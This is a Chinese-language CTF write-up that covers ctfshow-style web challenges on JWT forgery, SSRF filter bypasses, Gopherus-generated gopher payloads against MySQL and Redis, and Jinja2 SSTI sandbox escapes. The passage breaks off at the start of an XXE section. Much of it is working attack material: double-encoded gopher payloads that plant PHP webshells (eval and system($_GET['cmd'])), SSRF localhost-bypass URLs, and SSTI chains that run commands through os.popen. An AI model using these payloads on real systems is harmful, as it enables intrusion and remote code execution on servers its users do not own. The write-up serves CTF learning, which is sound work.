![1763552828717-ffe5b8c9-fd64-40cc-a53c-4b899b526381.png](1763552828717-ffe5b8c9-fd64-40cc-a53c-4b899b526381-633006.png)

写一个代码生成一下jwt

```bash
import jwt
from datetime import datetime

# 1. 核心配置：指定签名算法和密码（密钥）
SIGN_ALGORITHM = "HS256"  # 对称加密算法（推荐HS256/HS512，安全性更高）
SECRET_PASSWORD = "123456"  # 用于生成签名的密码（可替换为任意字符串，越长越安全）

# 2. JWT 载荷（Payload）
payload = {
    "iss": "admin",  # 签发者
    "iat": 1763550566,  # 签发时间（时间戳）
    "exp": 1763557766,  # 过期时间（时间戳）
    "nbf": 1763550566,  # 生效时间（时间戳）
    "sub": "admin",  # 主题（通常是用户名/用户ID）
    "jti": "de539d371780581a0b40c663da427a2a"  # 唯一标识
}

# 3. JWT 头部（Header）：算法自动与签名算法对齐
headers = {
    "alg": SIGN_ALGORITHM,  # 必须与签名算法一致（HS256/HS512等）
    "typ": "JWT"  # 令牌类型（固定为JWT）
}

# 4. 根据密码生成带签名的 JWT（核心步骤）
try:
    # encode 方法：用密码（SECRET_PASSWORD）作为密钥，按指定算法生成签名
    json_web_token = jwt.encode(
        payload=payload,
        key=SECRET_PASSWORD,  # 密码即密钥（对称算法的核心）
        algorithm=SIGN_ALGORITHM,
        headers=headers
    )
    
    # 打印结果
    print("生成的带签名 JWT：")
    print(json_web_token)
    print("\nJWT 结构解析（Header.Payload.Signature）：")
    parts = json_web_token.split(".")
    print(f"Header（Base64编码）: {parts[0]}")
    print(f"Payload（Base64编码）: {parts[1]}")
    print(f"Signature（密码生成的签名）: {parts[2]}")

except Exception as e:
    print(f"生成 JWT 失败：{e}")

# # 5. 验证签名（可选，用于验证 JWT 合法性）
# try:
#     # decode 方法：用相同密码验证签名，同时校验过期时间等
#     decoded_payload = jwt.decode(
#         jwt=json_web_token,
#         key=SECRET_PASSWORD,
#         algorithms=[SIGN_ALGORITHM],
#         options={"verify_exp": True}  # 验证过期时间（默认开启）
#     )
#     print("\n签名验证成功！解码后的 Payload：")
#     print(decoded_payload)
# except jwt.ExpiredSignatureError:
#     print("\n签名验证失败：JWT 已过期")
# except jwt.InvalidSignatureError:
#     print("\n签名验证失败：密码错误或 JWT 被篡改")
# except Exception as e:
#     print(f"\n签名验证失败：{e}")
```

输入就可以得到flag

## 348

过程同上，密码是aaab

## 349

给了一个app.js

```bash
/* GET home page. */
router.get('/', function(req, res, next) {
  res.type('html');#html类型
  var privateKey = fs.readFileSync(process.cwd()+'//public//private.key');#利用私钥生成
  var token = jwt.sign({ user: 'user' }, privateKey, { algorithm: 'RS256' });#使用RS256方式加密
  res.cookie('auth',token);#写在cookie中
  res.end('where is flag?');
  
});

router.post('/',function(req,res,next){
	var flag="flag_here";
	res.type('html');
	var auth = req.cookies.auth;
	var cert = fs.readFileSync(process.cwd()+'//public/public.key');  // get public key #读取本地的公钥
	jwt.verify(auth, cert, function(err, decoded) { #使用公钥验证 JWT 令牌的合法性，并解码出 JWT 中的载荷（Payload）数据。
	  if(decoded.user==='admin'){
	  	res.end(flag);
	  }else{
	  	res.end('you are not admin');
	  }
	});
});
```

自己建一个网站看一眼

##### 1、生成一份对公钥和私钥‘

密钥生成网站：<https://travistidwell.com/jsencrypt/demo/>

保存为private.key和public.key

放入项目的public目录下

##### 2、搭建本地网站

###### 1. 创建项目文件夹

新建一个文件夹（如 `jwt-demo`），项目结构最终如下：

```plain
jwt-demo/          # 项目根目录
├── public/        # 存放密钥文件
│   ├── private.key # 私钥（签名 JWT）
│   └── public.key  # 公钥（验证 JWT）
├── app.js         # 核心代码（Express 服务）
└── package.json   # 依赖配置文件
```

###### 2. 初始化项目 + 安装依赖

打开 CMD，进入项目根目录（`cd 你的项目路径/jwt-demo`），执行以下命令：

```bash
# 1. 初始化项目（生成 package.json，一路回车默认配置）
npm init -y

# 2. 安装核心依赖（Express + JWT + Cookie 解析）
npm install express jsonwebtoken cookie-parser fs-extra
```

* `express`：Node.js Web 框架（搭建网站核心）。
* `jsonwebtoken`：JWT 生成 / 验证库（对应代码中的 `jwt` 对象）。
* `cookie-parser`：解析客户端 Cookie（让 `req.cookies` 生效）。
* `fs-extra`：增强的文件操作（兼容原生 `fs`）。

##### 3. 编写核心代码（app.js）

在项目根目录创建 `app.js` 文件，复制以下代码（还原你提供的路由逻辑，补充必要依赖和配置）：

```bash
// 1. 引入依赖
const express = require('express');
const jwt = require('jsonwebtoken');
const fs = require('fs');
const cookieParser = require('cookie-parser');
const path = require('path');

// 2. 初始化 Express 应用
const app = express();
const port = 3000; // 本地端口（可修改为 8080 等）
```

##### 4. 放置密钥文件

将之前生成的 `private.key` 和 `public.key` 两个文件，复制到项目的 `public` 文件夹中（确保路径正确：`jwt-demo/public/private.key`）。

##### 5. 启动服务器

在 CMD 中进入项目根目录，执行：

```bash
node app.js
```

若输出以下内容，说明服务器启动成功：

```plain
Local server started! Visit: http://localhost:3000
POST request can be sent to: http://localhost:3000
```

##### 6. 测试流程（验证功能）

###### <font style="color:rgb(0, 0, 0);">1：访问 GET 路由（获取 JWT 令牌）</font>

* 打开浏览器，访问 `http://localhost:3000`。
* 页面显示 `where is flag?`，此时服务器已将 JWT 令牌写入浏览器 Cookie（键为 `auth`）。
* 验证 Cookie：浏览器按 F12 → 开发者工具 → Application → Cookies → `http://localhost:3000`，可看到 `auth` 字段（值为 JWT 令牌）。

###### <font style="color:rgb(0, 0, 0);">2：发送 POST 路由（验证 JWT 身份）</font>

当前 JWT 的 `user` 是 `user`，所以直接访问 POST 路由会返回「不是 admin」。

搭建网站好后就可以了

## web350

这个题也考JWT的三种常见的攻击方式之一把非对称算法 RS256 改为对称算法 HS256，用泄露的公钥签名数据，服务器尝试用公钥作为 secret 验证签名。也就是CVE-2016-5431漏洞

首先题目给了源码，然后和之前一样访问/public.key可以拿到公钥文件，那就和之前一样本地自己搭一下然后访问拿到新的jwt。这里注意一下要将源码的//routes换成//public然后将user换成admin。

# SSRF

## 351

```javascript
<?php
error_reporting(0);
highlight_file(__FILE__);
$url=$_POST['url'];
$ch=curl_init($url);
curl_setopt($ch, CURLOPT_HEADER, 0);
//作用：控制是否在响应结果中包含 HTTP 响应头（Header）。
curl_setopt($ch, CURLOPT_RETURNTRANSFER, 1);
//控制 cURL 执行后是否返回响应结果（而非直接输出）。以字符串形式返回
$result=curl_exec($ch);
// 执行请求并获取响应
curl_close($ch);
echo ($result);
?>
```

crul\_exec发送的请求是url形式，可以加GET和POST参数

这道题目直接`url=file://var/www/html/flag.php`

但是发现不行，可能是因为文件访问的权限不行

`url=[http://127.0.0.1/flag.php](http://127.0.0.1/flag.php)`

## 352

```javascript
<?php
error_reporting(0);
highlight_file(__FILE__);
$url=$_POST['url'];
$x=parse_url($url);
if($x['scheme']==='http'||$x['scheme']==='https'){
if(!preg_match('/localhost|127.0.0/')){
$ch=curl_init($url);
curl_setopt($ch, CURLOPT_HEADER, 0);
curl_setopt($ch, CURLOPT_RETURNTRANSFER, 1);
$result=curl_exec($ch);
curl_close($ch);
echo ($result);
}
else{
    die('hacker');
}
}
else{
    die('hacker');
}
?>
```

简而言之不能用`localhost`和`127.0.0`，那我们绕过就行了

```plain
八进制：0177.0.0.1；十六进制：0x7f.0.0.1；十进制：2130706433
利用[::]，http://[::]:80/ 会解析为 http://127.0.0.1
添加端口号，http://127.0.0.1:8080
利用句号，127。0。0。1 会解析为 127.0.0.1
url=http://0.0.0.0/flag.php
url=http://0/flag.php
url=http://127.127.127.127/flag.php
```

## 353

```php
<?php
  error_reporting(0);
highlight_file(__FILE__);
$url=$_POST['url'];
$x=parse_url($url);
if($x['scheme']==='http'||$x['scheme']==='https'){
  if(!preg_match('/localhost|127\.0\.|\。/i', $url)){
    $ch=curl_init($url);
    curl_setopt($ch, CURLOPT_HEADER, 0);
    curl_setopt($ch, CURLOPT_RETURNTRANSFER, 1);
    $result=curl_exec($ch);
    curl_close($ch);
    echo ($result);
  }
  else{
    die('hacker');
  }
}
else{
  die('hacker');
}
?>
```

又过滤了句号和127.0.开头的

同上

## 354

```php
<?php
error_reporting(0);
highlight_file(__FILE__);
$url=$_POST['url'];
$x=parse_url($url);
if($x['scheme']==='http'||$x['scheme']==='https'){
if(!preg_match('/localhost|1|0|。/i', $url)){
$ch=curl_init($url);
curl_setopt($ch, CURLOPT_HEADER, 0);
curl_setopt($ch, CURLOPT_RETURNTRANSFER, 1);
$result=curl_exec($ch);
curl_close($ch);
echo ($result);
}
else{
   die('hacker');
}
}
else{
   die('hacker');
}
?>
```

该题目利用一些域名解析后可以访问本地从而读取flag。

```php
sudo.cc    
safe.taobao.com
spoofed.burpcollaborator.net
www.ruiaxx.cn
```

这些都可以解析为0.0.0.0或者127.0.0.1

直接`http://`加上上面这些就行了

## 355

```php
 <?php
error_reporting(0);
highlight_file(__FILE__);
$url=$_POST['url'];
$x=parse_url($url);
if($x['scheme']==='http'||$x['scheme']==='https'){
$host=$x['host'];
if((strlen($host)<=5)){
$ch=curl_init($url);
curl_setopt($ch, CURLOPT_HEADER, 0);
curl_setopt($ch, CURLOPT_RETURNTRANSFER, 1);
$result=curl_exec($ch);
curl_close($ch);
echo ($result);
}
else{
   die('hacker');
}
}
else{
   die('hacker');
}
?> 
```

`parse_url`会将url拆分成不同的部分

| `scheme` | `http` | 协议（http/https/ftp 等） |
| :--- | :--- | :--- |
| `host` | `127.0.0.1` | 主机名（域名 / IP） |
| `port` | `8080` | 端口（默认 http:80、https:443） |
| `path` | `/flag.php` | 路径 |
| `query` | `id=1` | 查询参数 |

url=http://127.1/flag.php\
url=http://0/flag.php

在Linux中0代表本地

## 356

限制长度为3，同上

## 357

```php
<?php
error_reporting(0);
highlight_file(__FILE__);
$url=$_POST['url'];
$x=parse_url($url);
if($x['scheme']==='http'||$x['scheme']==='https'){
$ip = gethostbyname($x['host']);
echo '</br>'.$ip.'</br>';
if(!filter_var($ip, FILTER_VALIDATE_IP, FILTER_FLAG_NO_PRIV_RANGE | FILTER_FLAG_NO_RES_RANGE)) {
   die('ip!');
}
echo file_get_contents($_POST['url']);
}
else{
   die('scheme');
}
?>
```

gethostbyname是返回主机的IP地址

filter\_var — 使用特定的过滤器过滤一个变量

FILTER\_VALIDATE\_IP - 验证是否为有效的IP地址

FILTER\_FLAG\_NO\_PRIV\_RANGE - 排除私有IP地址

FILTER\_FLAG\_NO\_RES\_RANGE 排除保留IP地址 如回环地址127.0.0.1

要求是公网的地址

方法一：

过DNS重绑定的方法去绕过检测。\
https://lock.cmpxchg8b.com/rebinder.html?tdsourcetag=s\_pctim\_aiomsg

方法二：

在自己的服务器上创建文件重新返回本地ip

```php
<?php
    header("Location:http://127.0.0.1/flag.php", true, 302);
?>
```

搭建完这个直接传入就行了

## 358

```php
<?php
error_reporting(0);
highlight_file(__FILE__);
$url=$_POST['url'];
$x=parse_url($url);
if(preg_match('/^http:\/\/ctf\..*show$/i',$url)){
    echo file_get_contents($url);
}
```

正则绕过要求满足：http:// 后开头是 ctf.  结尾是 show

payload:

<http://ctf.@127.0.0.1/flag.php> #show

原因：

```
parse_url()函数在读取url时会读取@字符后的地址，加#号是注释掉show，不会影响到前面的内容。

也可以用 ? [http://ctf.@127.0.0.1/flag.php?show](http://ctf.@127.0.0.1/flag.php?show)，问号在url中也是隔断符，不会影响前面的内容。
```

还是事，可以自己编辑服务器做

## 359

题目给了提示，是打无密码的mysql

使用Gopherus工具

Gopherus 是一款 CTF 场景中常用的 Gopher 协议 Payload 生成工具，核心用于利用 SSRF（服务器端请求伪造）漏洞，通过构造恶意 Gopher 协议请求，攻击内网中的中间件（如 MySQL、Redis、FastCGI 等），最终实现命令执行、数据泄露等攻击效果。

Gopher 是一种早期的互联网协议（比 HTTP 更简洁），默认端口 70，支持双向数据传输。其核心特点是：可以将任意二进制数据封装成 Gopher 请求发送，且很多服务（如 MySQL、Redis）支持通过 Gopher 协议接收命令。

使用方法直接python打开就行了

`gopherus --exploit mysql`针对mysql进行操作

填入用户名`root`

填入需要使用的语句`select '<?php @eval($_POST[1]);?>' into outfile '/var/www/html/guan.php';`

下面是生成的rce

```php
gopher://127.0.0.1:3306/_%a3%00%00%01%85%a6%ff%01%00%00%00%01%21%00%00%00%00%00%00%00%00%00%00%00%00%00%00%00%00%00%00%00%00%00%00%00%72%6f%6f%74%00%00%6d%79%73%71%6c%5f%6e%61%74%69%76%65%5f%70%61%73%73%77%6f%72%64%00%66%03%5f%6f%73%05%4c%69%6e%75%78%0c%5f%63%6c%69%65%6e%74%5f%6e%61%6d%65%08%6c%69%62%6d%79%73%71%6c%04%5f%70%69%64%05%32%37%32%35%35%0f%5f%63%6c%69%65%6e%74%5f%76%65%72%73%69%6f%6e%06%35%2e%37%2e%32%32%09%5f%70%6c%61%74%66%6f%72%6d%06%78%38%36%5f%36%34%0c%70%72%6f%67%72%61%6d%5f%6e%61%6d%65%05%6d%79%73%71%6c%4a%00%00%00%03%73%65%6c%65%63%74%20%27%3c%3f%70%68%70%20%40%65%76%61%6c%28%24%5f%50%4f%53%54%5b%31%5d%29%3b%3f%3e%27%20%69%6e%74%6f%20%6f%75%74%66%69%6c%65%20%27%2f%76%61%72%2f%77%77%77%2f%68%74%6d%6c%2f%67%75%61%6e%2e%70%68%70%27%3b%01%00%00%00%01
```

这里的SSRF漏洞是由于curl\_exec()函数引起的，因此需要给后面的url再次进行编码，不然传过去会将%进行解码。

```php
gopher://127.0.0.1:3306/_%25%61%33%25%30%30%25%30%30%25%30%31%25%38%35%25%61%36%25%66%66%25%30%31%25%30%30%25%30%30%25%30%30%25%30%31%25%32%31%25%30%30%25%30%30%25%30%30%25%30%30%25%30%30%25%30%30%25%30%30%25%30%30%25%30%30%25%30%30%25%30%30%25%30%30%25%30%30%25%30%30%25%30%30%25%30%30%25%30%30%25%30%30%25%30%30%25%30%30%25%30%30%25%30%30%25%30%30%25%37%32%25%36%66%25%36%66%25%37%34%25%30%30%25%30%30%25%36%64%25%37%39%25%37%33%25%37%31%25%36%63%25%35%66%25%36%65%25%36%31%25%37%34%25%36%39%25%37%36%25%36%35%25%35%66%25%37%30%25%36%31%25%37%33%25%37%33%25%37%37%25%36%66%25%37%32%25%36%34%25%30%30%25%36%36%25%30%33%25%35%66%25%36%66%25%37%33%25%30%35%25%34%63%25%36%39%25%36%65%25%37%35%25%37%38%25%30%63%25%35%66%25%36%33%25%36%63%25%36%39%25%36%35%25%36%65%25%37%34%25%35%66%25%36%65%25%36%31%25%36%64%25%36%35%25%30%38%25%36%63%25%36%39%25%36%32%25%36%64%25%37%39%25%37%33%25%37%31%25%36%63%25%30%34%25%35%66%25%37%30%25%36%39%25%36%34%25%30%35%25%33%32%25%33%37%25%33%32%25%33%35%25%33%35%25%30%66%25%35%66%25%36%33%25%36%63%25%36%39%25%36%35%25%36%65%25%37%34%25%35%66%25%37%36%25%36%35%25%37%32%25%37%33%25%36%39%25%36%66%25%36%65%25%30%36%25%33%35%25%32%65%25%33%37%25%32%65%25%33%32%25%33%32%25%30%39%25%35%66%25%37%30%25%36%63%25%36%31%25%37%34%25%36%36%25%36%66%25%37%32%25%36%64%25%30%36%25%37%38%25%33%38%25%33%36%25%35%66%25%33%36%25%33%34%25%30%63%25%37%30%25%37%32%25%36%66%25%36%37%25%37%32%25%36%31%25%36%64%25%35%66%25%36%65%25%36%31%25%36%64%25%36%35%25%30%35%25%36%64%25%37%39%25%37%33%25%37%31%25%36%63%25%34%61%25%30%30%25%30%30%25%30%30%25%30%33%25%37%33%25%36%35%25%36%63%25%36%35%25%36%33%25%37%34%25%32%30%25%32%37%25%33%63%25%33%66%25%37%30%25%36%38%25%37%30%25%32%30%25%34%30%25%36%35%25%37%36%25%36%31%25%36%63%25%32%38%25%32%34%25%35%66%25%35%30%25%34%66%25%35%33%25%35%34%25%35%62%25%33%31%25%35%64%25%32%39%25%33%62%25%33%66%25%33%65%25%32%37%25%32%30%25%36%39%25%36%65%25%37%34%25%36%66%25%32%30%25%36%66%25%37%35%25%37%34%25%36%36%25%36%39%25%36%63%25%36%35%25%32%30%25%32%37%25%32%66%25%37%36%25%36%31%25%37%32%25%32%66%25%37%37%25%37%37%25%37%37%25%32%66%25%36%38%25%37%34%25%36%64%25%36%63%25%32%66%25%36%37%25%37%35%25%36%31%25%36%65%25%32%65%25%37%30%25%36%38%25%37%30%25%32%37%25%33%62%25%30%31%25%30%30%25%30%30%25%30%30%25%30%31
```

然后在check.php中可以找到注入点参数returl

![1764070098945-d184afa7-3d22-4397-ad1e-1d2c71adaaa5.png](1764070098945-d184afa7-3d22-4397-ad1e-1d2c71adaaa5-425126.png)

这个returl参数输入的是一个url，所以直接猜测是注入点，然后用Gopher协议直接注入

通过BP注入进去然后蚁剑连接就行了。

## 360

哇，好眼熟

```php
<?php
error_reporting(0);
highlight_file(__FILE__);
$url=$_POST['url'];
$ch=curl_init($url);
curl_setopt($ch, CURLOPT_HEADER, 0);
curl_setopt($ch, CURLOPT_RETURNTRANSFER, 1);
$result=curl_exec($ch);
curl_close($ch);
echo ($result);
?>
```

第一题的指令试一下，发现找不到flag.php这个文件

看一下提示，是打redis

那么直接使用就行了，他会问你是打什么，你输入打php的shell

后面默认的命令和路径不需要考虑

<font style="color:rgb(77, 77, 77);">生成默认木马：</font><font style="color:rgb(78, 161, 219) !important;">shell</font><font style="color:rgb(77, 77, 77);">.php 密码是cmd</font>

```php
gopher://127.0.0.1:6379/_%2A1%0D%0A%248%0D%0Aflushall%0D%0A%2A3%0D%0A%243%0D%0Aset%0D%0A%241%0D%0A1%0D%0A%2434%0D%0A%0A%0A%3C%3Fphp%20system%28%24_GET%5B%27cmd%27%5D%29%3B%20%3F%3E%0A%0A%0D%0A%2A4%0D%0A%246%0D%0Aconfig%0D%0A%243%0D%0Aset%0D%0A%243%0D%0Adir%0D%0A%2413%0D%0A/var/www/html%0D%0A%2A4%0D%0A%246%0D%0Aconfig%0D%0A%243%0D%0Aset%0D%0A%2410%0D%0Adbfilename%0D%0A%249%0D%0Ashell.php%0D%0A%2A1%0D%0A%244%0D%0Asave%0D%0A%0A
```

转换一下url

```php
gopher://127.0.0.1:6379/_%25%32%41%31%25%30%44%25%30%41%25%32%34%38%25%30%44%25%30%41%66%6c%75%73%68%61%6c%6c%25%30%44%25%30%41%25%32%41%33%25%30%44%25%30%41%25%32%34%33%25%30%44%25%30%41%73%65%74%25%30%44%25%30%41%25%32%34%31%25%30%44%25%30%41%31%25%30%44%25%30%41%25%32%34%33%34%25%30%44%25%30%41%25%30%41%25%30%41%25%33%43%25%33%46%70%68%70%25%32%30%73%79%73%74%65%6d%25%32%38%25%32%34%5f%47%45%54%25%35%42%25%32%37%63%6d%64%25%32%37%25%35%44%25%32%39%25%33%42%25%32%30%25%33%46%25%33%45%25%30%41%25%30%41%25%30%44%25%30%41%25%32%41%34%25%30%44%25%30%41%25%32%34%36%25%30%44%25%30%41%63%6f%6e%66%69%67%25%30%44%25%30%41%25%32%34%33%25%30%44%25%30%41%73%65%74%25%30%44%25%30%41%25%32%34%33%25%30%44%25%30%41%64%69%72%25%30%44%25%30%41%25%32%34%31%33%25%30%44%25%30%41%2f%76%61%72%2f%77%77%77%2f%68%74%6d%6c%25%30%44%25%30%41%25%32%41%34%25%30%44%25%30%41%25%32%34%36%25%30%44%25%30%41%63%6f%6e%66%69%67%25%30%44%25%30%41%25%32%34%33%25%30%44%25%30%41%73%65%74%25%30%44%25%30%41%25%32%34%31%30%25%30%44%25%30%41%64%62%66%69%6c%65%6e%61%6d%65%25%30%44%25%30%41%25%32%34%39%25%30%44%25%30%41%73%68%65%6c%6c%2e%70%68%70%25%30%44%25%30%41%25%32%41%31%25%30%44%25%30%41%25%32%34%34%25%30%44%25%30%41%73%61%76%65%25%30%44%25%30%41%25%30%41
```

但是输入进去有乱码，不是很行的样子

所以还是改一下shell，改成`<?php eval(system("tac f*"));?>`就行了

# SSTI

运行<code><u>fenjing webui</u></code>

需要将输入的语句进行两个大括号框起来才能动态解析

先找到传参点是name

现在框架下的网站都是通过类搭建所有的网页，其中的元素基本都是类

所以可以通过类找到上层的基类然后调用基类的某个子类进行注入

## 361

通过`"".__class__`找到现在使用的这个类是什么

`"".__class__.__bases__[0]`获取基类列表

`"".__class__.__bases__[0].__subclasses__()`获取这个基类下面的所有子类

我们要使用的是`os.popen`这个类下的这个函数，作用是执行系统命令。

![1764074037099-618ebf23-0378-420e-a3da-4bdc0511b549.png](1764074037099-618ebf23-0378-420e-a3da-4bdc0511b549-574524.png)

接下来就是在这一坨类中间找到os这个类

发现是一个叫做`os._wrap_close`的类

是第133个类，所以调用\[132]

`"".__class__.__bases__[0].__subclasses__()[132]`调用os这个类

"`".__class__.__bases__[0].__subclasses__()[132].__init__.__globals__`访问这个类初始化时候的所有的初始变量

"`.__class__.__bases__[0].__subclasses__()[132].__init__.__globals__['popen']`找到初始化时候的`popen`变量

`"".__class__.__bases__[0].__subclasses__()[132].__init__.__globals__['popen']('cat /flag')`直接把这个`popen`当作参数执行命令就行了

但是问题是命令执行后返回的是执行命令的通道，就是说返回的是两者进行沟通的道路而非沟通的内容，所以需要`read()`函数进行读取

```php
"".__class__.__bases__[0].__subclasses__()[132].__init__.__globals__['popen']('cat /flag').read()
```

![1764074378659-20129ed0-5a4c-4ad1-b31b-31d6f29e9d82.png](1764074378659-20129ed0-5a4c-4ad1-b31b-31d6f29e9d82-891472.png)

获取payload

## 362

其实和上一道题目差不多，就是过滤了`3`和`2`两个字符、

按照全角数字输入就行了

## 363

和上一道题目相比又禁用了""，索性不加了

传参会自动过滤双引号，所以直接不加了就行了

用x代替就行了

```php
?name={{x.__init__.__globals__[request.args.a].eval(request.args.b)}}&a=__builtins__&b=__import__('os').popen('cat /flag').read()
```

## 364

过滤了arg，但是其实和我使用的payload没有什么关系

可以使用cookie的方式直接写进去

```php
?name={{x.__init__.__globals__[request.cookies.x1].eval(request.cookies.x2)}}
```

```php
x1=__builtins__;x2=__import__('os').popen('cat /flag').read()
```

## 365

和上一道题目相比又过滤了`" ' [ arg`这几个东西

所以`__base__[0]`是不能用了

`__getitem__(0)`等价于`[0]`

所以直接用`__getitem__`将所有的`[]`都替换就行了

至于shell的代码不能用"",直接cookie传参就行了

```php
{{x.__class__.__bases__.__getitem__(0).__subclasses__().__getitem__(132).__init__.__globals__.popen(request.cookies.a)}}
a tac /flag
```

`request.values.a`：从请求参数（GET/POST 均可）中获取键为 `a` 的值（比如你传 `a=whoami`，就等价于执行 `whoami` 命令）；

`shell=True`：控制是否通过系统 shell 解析命令；

`stdout=-1`：控制命令输出的捕获方式；

## 366

不能使用下划线了，难受

但是还有attr过滤器，相当于使用了attr后面包括的内容，即

attr("**base**") 的作用相当于\_\_base\_\_

所以用attr将所有的变量都转换到cookie中就行了

但是没有成功，不知道为什么，难受。

可以利用其他的语句

<code>?name={{lipsum.__globals__.os.popen(request.values.a).read()}}&a =cat /flag</code>这里含有下划线的部分就是`lipsum.__globals__`这一部分

`(lipsum | attr(request.values.b))`

这里的`|`将`lipsum`（模块对象）传给`attr`过滤器，等价于执行：`attr(lipsum, request.values.b)`

结合`b=__globals__`，最终效果是：`attr(lipsum, '__globals__')` → 即获取`lipsum`模块的全局变量字典（等同于`lipsum.__globals__`）。

通过利用get请求将含有下划线的通过b传入就可以绕过过滤，再通过attr的方式返回一个属性而不返回项目

```php
?name={{(lipsum | attr(request.values.b)).os.popen(request.values.a).read()}}&a=cat /flag&b=__globals__
```

<code><font style="color:rgba(0, 0, 0, 0.85);">lipsum</font></code><font style="color:rgba(0, 0, 0, 0.85);">是一个 Python 模块（第三方库），每个模块在加载时会创建一个</font>**全局命名空间字典**<font style="color:rgba(0, 0, 0, 0.85);">（即</font><code><font style="color:rgba(0, 0, 0, 0.85);">模块名.__globals__</font></code><font style="color:rgba(0, 0, 0, 0.85);">），这个字典中存储了模块内定义 / 导入的所有变量、函数、类和模块引用。</font>

所以这里直接.os就可以直接找到os的数据

<code><font style="color:rgba(0, 0, 0, 0.85);">|</font></code><font style="color:rgba(0, 0, 0, 0.85);">是</font>**过滤器（Filter）的分隔符**<font style="color:rgba(0, 0, 0, 0.85);">，作用是将左侧的变量 / 对象传递给右侧的过滤器函数进行处理，本质是 “管道操作”—— 把左边的结果作为右边过滤器的输入，返回处理后的新值。</font>

## 367

过滤了`os`

但是感觉其实只要不过滤`request`就不需要担心，可以从`request`中获取

```php
?name={{(lipsum|attr(request.values.a)).get(request.values.b).popen(request.values.c).read()}}&a=__globals__&b=os&c=cat /flag
```

我应该早点发现的，cookie方法被禁用了，所以一直拿不出数据来

## 368

这一次过滤了请求了request，但是只限于再{{}}这个里面，就很神奇，使用{%%}就能绕过

上一道题目的payload直接把{}换成{%%}就行了

## 369

过滤了requests

```php
?name=
{% set po=dict(po=a,p=a)|join%}
{% set a=(()|select|string|list)|attr(po)(24)%}
{% set ini=(a,a,dict(init=a)|join,a,a)|join()%}
{% set glo=(a,a,dict(globals=a)|join,a,a)|join()%}
{% set geti=(a,a,dict(getitem=a)|join,a,a)|join()%}
{% set built=(a,a,dict(builtins=a)|join,a,a)|join()%}
{% set x=(q|attr(ini)|attr(glo)|attr(geti))(built)%}
{% set chr=x.chr%}
{% set file=chr(47)%2bchr(102)%2bchr(108)%2bchr(97)%2bchr(103)%}
{%print(x.open(file).read())%}
```

#### <font style="color:rgb(0, 0, 0);">1.</font><font style="color:rgb(0, 0, 0);"> </font>`{% set po=dict(po=a,p=a)|join%}`

* `dict(po=a,p=a)`：创建字典`{'po': a, 'p': a}`（此时`a`尚未定义，值为`None`）。
* `|join`：将字典的键拼接成字符串 → `'pop'`（字典`join`会拼接键，而非值）。
* 最终`po = 'pop'`（后续用于调用`list.pop()`方法）。

#### <font style="color:rgb(0, 0, 0);">2.</font><font style="color:rgb(0, 0, 0);"> </font>`{% set a=(()|select|string|list)|attr(po)(24)%}`

这一步是**获取字符**<code>**'_'**</code>，拆解：

* `()`：空元组。
* `|select`：调用 Jinja2 的`select`过滤器，返回一个迭代器对象（`<generator object select_or_reject at 0x...>`）。
* `|string`：将迭代器对象转为字符串，格式类似`'<generator object select_or_reject at 0x7fxxxx>'`。
* `|list`：将字符串转为字符列表（每个字符为列表元素）。
* `|attr(po)(24)`：`attr(po)`即`attr('pop')`，调用列表的`pop(24)`方法（取列表第 24 个元素并删除）。
  * 迭代器字符串的第 24 个字符通常是`'_'`（下划线），因此`a = '_'`。

#### <font style="color:rgb(0, 0, 0);">3.</font><font style="color:rgb(0, 0, 0);"> </font>`{% set ini=(a,a,dict(init=a)|join,a,a)|join()%}`

* `a='_'`，`dict(init=a)|join`拼接字典键得`'init'`。
* 拼接结果：`'_' + '_' + 'init' + '_' + '_'` → `ini = '__init__'`（Python 对象的初始化方法名）。

#### <font style="color:rgb(0, 0, 0);">4.</font><font style="color:rgb(0, 0, 0);"> </font>`{% set glo=(a,a,dict(globals=a)|join,a,a)|join()%}`

* `dict(globals=a)|join`拼接键得`'globals'`。
* 拼接结果：`'__globals__'`（模块 / 函数的全局命名空间属性）。

#### <font style="color:rgb(0, 0, 0);">5.</font><font style="color:rgb(0, 0, 0);"> </font>`{% set geti=(a,a,dict(getitem=a)|join,a,a)|join()%}`

* `dict(getitem=a)|join`拼接键得`'getitem'`。
* 拼接结果：`'__getitem__'`（Python 的索引访问魔法方法，等价于`[]`）。

#### <font style="color:rgb(0, 0, 0);">6.</font><font style="color:rgb(0, 0, 0);"> </font>`{% set built=(a,a,dict(builtins=a)|join,a,a)|join()%}`

* `dict(builtins=a)|join`拼接键得`'builtins'`。
* 拼接结果：`'__builtins__'`（Python 的内置模块，包含`open`、`eval`等函数）。

#### <font style="color:rgb(0, 0, 0);">7.</font><font style="color:rgb(0, 0, 0);"> </font>`{% set x=(q|attr(ini)|attr(glo)|attr(geti))(built)%}`

这一步是**获取**<code>**__builtins__**</code>**模块**，拆解：

* `q`：模板上下文的任意对象（假设是某个函数 / 类实例，比如`request`或默认的环境对象）。
* `|attr(ini)`：`attr('__init__')` → 获取对象的`__init__`方法（构造函数）。
* `|attr(glo)`：`attr('__globals__')` → 获取`__init__`方法的全局命名空间字典。
* `|attr(geti)`：`attr('__getitem__')` → 获取字典的`__getitem__`方法（即`[]`）。
* `(built)`：调用`__getitem__('__builtins__')` → 从全局字典中取出`__builtins__`模块。
* 最终`x = __builtins__`（Python 内置对象集合）。

#### <font style="color:rgb(0, 0, 0);">8.</font><font style="color:rgb(0, 0, 0);"> </font>`{% set chr=x.chr%}`

* `x.chr`即`__builtins__.chr` → 获取`chr()`函数（将 ASCII 码转为字符）。

#### <font style="color:rgb(0, 0, 0);">9.</font><font style="color:rgb(0, 0, 0);"> </font>`{% set file=chr(47)%2bchr(102)%2bchr(108)%2bchr(97)%2bchr(103)%}`

* `chr(47)` → `'/'`，`chr(102)`→`'f'`，`chr(108)`→`'l'`，`chr(97)`→`'a'`，`chr(103)`→`'g'`。
* `%2b`是 URL 编码的`+`（拼接字符串），最终`file = '/flag'`。

#### <font style="color:rgb(0, 0, 0);">10.</font><font style="color:rgb(0, 0, 0);"> </font>`{%print(x.open(file).read())%}`

* `x.open`即`__builtins__.open` → 打开文件`/flag`。
* `.read()`读取文件内容并通过`print`输出 → 最终获取`/flag`的内容。

# XXE

## 373

```php
<?php
 
/*
# -*- coding: utf-8 -*-
# @Author: h1xa
# @Date:   2021-01-07 12:59:52
# @Last Modified by:   h1xa
# @Last Modified time: 2021-01-07 13:36:47
# @email: h1xa@ctfer.com
# @link: https://ctfer.com
*/
 
error_reporting(0);
libxml_disable_entity_loader(false);
$xmlfile = file_get_contents('php://input');
if(isset($xmlfile)){
    $dom = new DOMDocument();
